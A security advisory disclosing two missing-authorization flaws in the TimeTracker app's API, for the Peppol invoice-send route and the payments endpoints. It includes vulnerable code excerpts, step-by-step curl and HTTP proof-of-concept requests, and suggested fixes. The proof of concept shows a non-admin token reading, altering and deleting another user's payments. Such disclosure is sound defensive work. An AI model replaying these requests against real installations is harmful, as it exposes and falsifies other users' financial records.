https://github.com/DRYTRIX/TimeTracker/

## Finding 1: Missing ownership check on POST /api/v1/invoices/{id}/send-peppol allows cross-user Peppol invoice submission

## Disclosure

 - 29 Oct 2026 - reported via https://github.com/DRYTRIX/TimeTracker/security/advisories/GHSA-hg43-rw3h-j6v9
 - 25 Nov 2026 - closed, no reason given
 - 1 Dec 2026 - disclosed

### Version
<= 5.18.4

### CWE
CWE-862: Missing Authorization

## Summary

`POST /api/v1/invoices/<invoice_id>/send-peppol` in `app/routes/api_v1_invoices.py` is the API-token-authenticated twin of the session-based web route `POST /invoices/<invoice_id>/send-peppol`. The web route checks that the requester is an admin or the invoice's owner (`invoice.created_by == current_user.id`) before calling the Peppol send service. The API route loads the invoice by ID and calls the same service directly with no such check. Any user holding an API token with the `write:invoices` scope, a routine non-admin scope, can trigger a Peppol e-invoicing submission of any other user's or team's invoice by ID.

## Details

The web route, `app/routes/invoices.py`, `send_invoice_peppol_route`:

```python
invoice = Invoice.query.get_or_404(invoice_id)
if not current_user.is_admin and invoice.created_by != current_user.id:
    return jsonify({"error": "Permission denied"}), 403
```

The API route, `app/routes/api_v1_invoices.py`, `send_invoice_peppol_api`, whose own docstring describes it as the API twin of that route:

```python
invoice = Invoice.query.get(invoice_id)
if not invoice:
    return error_response("Invoice not found", status_code=404)
service = PeppolService()
success, tx, message = service.send_invoice(invoice=invoice, triggered_by_user_id=g.api_user.id)
```

There is no `is_admin` check and no `created_by` comparison. `PeppolService.send_invoice()` also performs no ownership check; it relies entirely on the caller. Every other invoice endpoint in the same file (`GET /api/v1/invoices/<id>`, `GET /api/v1/invoices/<id>/pdf`) correctly enforces ownership through `InvoiceService`, returning 403 for a non-owner, non-admin caller. This route is the exception.

## Proof of Concept

1. Two ordinary users were created, `alice` (id 2) and `bob` (id 3), each issued their own API token with scope `read:invoices,write:invoices,read:projects,write:projects,read:clients,write:clients,read:time_entries,write:time_entries` through the instance's normal admin API-token-issuance flow (the standard way a self-hosted instance grants a user a token for their own invoicing automation).

2. Using bob's token, bob created his own client, project, and invoice:

```
curl -H "Authorization: Bearer <bob-token>" -H "Content-Type: application/json" -X POST http://<host>/api/v1/clients -d '{"name":"Bob Secret Client","email":"bobclient@example.com"}'
curl -H "Authorization: Bearer <bob-token>" -H "Content-Type: application/json" -X POST http://<host>/api/v1/projects -d '{"name":"Bob Secret Project","client_id":1}'
curl -H "Authorization: Bearer <bob-token>" -H "Content-Type: application/json" -X POST http://<host>/api/v1/invoices -d '{"project_id":1,"client_id":1,"client_name":"Bob Secret Client","client_email":"bobclient@example.com","due_date":"2026-12-01","notes":"Confidential invoice belonging to bob"}'
```

Result: invoice id 1, `created_by: 3` (bob).

3. Using alice's token (user id 2, not the owner), confirmed the properly-checked endpoints correctly deny access:

```
curl -H "Authorization: Bearer <alice-token>" http://<host>/api/v1/invoices/1
-> 403 {"error":"Permission denied", ...}

curl -H "Authorization: Bearer <alice-token>" http://<host>/api/v1/invoices/1/pdf
-> 403 {"error":"Permission denied", ...}
```

4. Using the same alice token against the Peppol-send endpoint on bob's invoice:

```
curl -H "Authorization: Bearer <alice-token>" -H "Content-Type: application/json" -X POST http://<host>/api/v1/invoices/1/send-peppol -d '{}'
-> 400 {"message":"Failed to send via Peppol", "success":false, ...}
```

This is a business-logic failure (Peppol not configured on the test instance), not a 403 permission denial. Server-side request logs confirm the two read endpoints short-circuited at 403 while this request reached 400 only after being processed by the Peppol send service, with bob's invoice object, triggered under alice's own user id. On an instance with a Peppol access point configured, this identical request from alice would have proceeded to build and transmit bob's invoice data over Peppol.

5. Repeating the same action through the session-based web route (`POST /invoices/1/send-peppol`) with alice's own logged-in session instead of her API token does correctly return 403, confirming the gap is specific to the `/api/v1` route and not a property of the Peppol feature itself.

## Impact

A non-admin API token holder can force submission of another user's invoice to the Peppol network, exposing that invoice's client identity, amounts, and line items to whatever external recipient the forged submission names, and causing duplicate or premature e-invoice delivery for the real owner.

## Suggested Fix (not independently implemented or tested)

Add the same ownership check already present in `send_invoice_peppol_route` to `send_invoice_peppol_api` (and to `PeppolService.send_invoice()` itself, so every caller is protected rather than relying on each route to remember to check), checking `g.api_user.is_admin or invoice.created_by == g.api_user.id` before calling the Peppol service, returning 403 otherwise, matching the existing pattern already used by the other invoice API endpoints in the same file.

---

## Finding 2: Missing ownership check on the Payments API lets any token holder read/modify/delete any user's payments

## Disclosure

 - 7 Nov 2026 - reported via https://github.com/DRYTRIX/TimeTracker/security/advisories/GHSA-hx7r-fh49-7j53
 - 25 Nov 2026 - closed, no reason given
 - 1 Dec 2026 - disclosed

### Version
<= 5.19.0

### CWE
CWE-862: Missing Authorization

## Summary

The `/api/v1/payments` REST API endpoints (`GET /api/v1/payments`, `GET /api/v1/payments/<id>`, `POST /api/v1/payments`, `PATCH /api/v1/payments/<id>`, `DELETE /api/v1/payments/<id>`, defined in `app/routes/api_v1_payments.py`) check only that the caller's API token carries the `read:payments` or `write:payments` scope (`@require_api_token(...)` in `app/utils/api_auth.py`). None of the five handlers, and neither `PaymentService.update_payment` nor `PaymentService.delete_payment` underneath them (`app/services/payment_service.py`), ever compares the payment's invoice's `created_by` against the calling user, or checks the calling user's admin status. `list_payments` has no filter beyond an optional caller-supplied `invoice_id`; `get_payment` fetches by primary key alone; `update_payment`/`delete_payment` take `user_id` only as an unused audit parameter.

This is inconsistent with the rest of the codebase for the identical resource and for sibling resources in the same API surface: `app/routes/payments.py` (the session-based web route) checks `current_user.is_admin or payment.invoice.created_by == current_user.id` on every handler; `app/routes/api_v1_expenses.py` checks `g.api_user.is_admin or expense.user_id == g.api_user.id`; `app/routes/api_v1_invoices.py` passes `user_id=g.api_user.id, is_admin=g.api_user.is_admin` into its service layer on every call. Payments is the one resource where that check was never added.

Because API tokens are issued by an admin to a specific user with a chosen scope (`/admin/api-tokens`), and granting a non-admin user a token scoped only to `read:payments`/`write:payments` for an accounting integration is an ordinary, expected use of the feature, any user holding such a token can use it to list every payment in the installation, read any individual payment's amount/method/reference/notes by ID, and modify or delete any payment, regardless of which other user's invoice it belongs to.

## Details

`app/routes/api_v1_payments.py` handlers call straight into `PaymentService` with no ownership filter. `list_payments` filters only by an optional caller-supplied `invoice_id`; `get_payment` fetches by primary key alone; `update_payment`/`delete_payment` take `user_id` only as an unused audit parameter. Compare to `app/routes/payments.py` (session-based), which checks `current_user.is_admin or payment.invoice.created_by == current_user.id` on every handler, and `app/routes/api_v1_expenses.py`, which checks `g.api_user.is_admin or expense.user_id == g.api_user.id`.

## Proof of Concept

Environment: a disposable local instance of DRYTRIX/TimeTracker at commit `d2d7d53024782a5d5879fb1a449908f50e4022dd` (past the tagged `5.19.0` release), SQLite backend, `ALLOW_SELF_REGISTER=true`, two accounts: `admin` (admin role) and a second, ordinary non-admin account (the low-privilege account).

1. As `admin`, issue two API tokens via `POST /admin/api-tokens`:
   - One admin-scoped token (`"scopes":"admin:all"`) used only to seed test data.
   - One token issued to the non-admin account's user ID, scoped to exactly `"scopes":"read:payments,write:payments"`.

2. Using the admin token, create a client, a project, an invoice owned by `admin` (`created_by: 1`), and a completed payment on that invoice:

```
POST /api/v1/clients    {"name":"Acme Secret Client"}
POST /api/v1/projects   {"name":"Secret Project","client_id":1}
POST /api/v1/invoices   {"client_id":1,"project_id":1,"client_name":"Acme Secret Client","due_date":"2026-12-01","items":[{"description":"Confidential consulting work","quantity":1,"unit_price":5000}]}
POST /api/v1/payments   {"invoice_id":1,"amount":5000,"method":"bank_transfer","reference":"WIRE-CONFIDENTIAL-99812","notes":"Client wire transfer - confidential"}
```

Response confirms payment `id: 1`, `received_by: 1` (admin), tied to invoice `id: 1`, `created_by: 1` (admin).

3. Using the non-admin account's own token (scoped only `read:payments,write:payments`), list all payments:

```
GET /api/v1/payments
Authorization: Bearer <non-admin token>
```

Response includes the admin-owned payment in full:

```
{"payments":[{"id":1,"invoice_id":1,"amount":5000.0,"method":"bank_transfer","reference":"WIRE-CONFIDENTIAL-99812","notes":"Client wire transfer - confidential", ...}], ...}
```

4. Using the same non-admin token, fetch the payment directly by ID:

```
GET /api/v1/payments/1
Authorization: Bearer <non-admin token>
```

Returns the same full payment record.

5. For comparison, using the non-admin account's session cookie (not the API token) against the equivalent web route:

```
GET /payments/1
```

Returns a 302 redirect away from the page (the ownership check in `app/routes/payments.py` blocks it), confirming the same user is denied through the UI but not through the API for the identical resource.

6. Using the non-admin token, modify the admin-owned payment:

```
PATCH /api/v1/payments/1
Authorization: Bearer <non-admin token>
{"amount": 1, "notes": "tampered-by-alice"}
```

Response: `{"message":"Payment updated successfully","payment":{"amount":1.0,"notes":"tampered-by-alice", ...}}`. Re-fetching with the admin token confirms the tampered amount and notes persisted.

7. Using the non-admin token, delete the admin-owned payment:

```
DELETE /api/v1/payments/1
Authorization: Bearer <non-admin token>
```

Response: `{"message":"Payment deleted successfully"}`. Re-fetching `GET /api/v1/payments/1` with the admin token returns 404 ("Resource not found"), confirming the deletion persisted.

## Impact

Any user holding an API token scoped to `read:payments` and/or `write:payments`, no matter how low that user's own role or how narrow the stated intent of the grant, can enumerate, read, tamper with, and permanently delete every payment record in the installation, including payments on invoices and clients that user has no relationship to. This exposes financial records (amounts, payment methods, bank references, notes) across the whole user base to any single granted integration token, and lets that token's holder falsify or erase payment history, including flipping an invoice's recorded payment status by altering or deleting the payments that back it. This is a complete break of the per-user data isolation that every other resource in the same API surface, and the web UI for this exact resource, enforces.

## Suggested Fix (not independently implemented or tested)

Scope every `api_v1_payments.py` handler and both `PaymentService` methods by the calling user's ID and admin status, the same way `api_v1_expenses.py`, `api_v1_invoices.py`, and the session-based `payments.py` route already do, filtering `list_payments` to the caller's own invoices unless admin, and checking `is_admin or payment.invoice.created_by == user_id` before returning, updating, or deleting an individual payment.
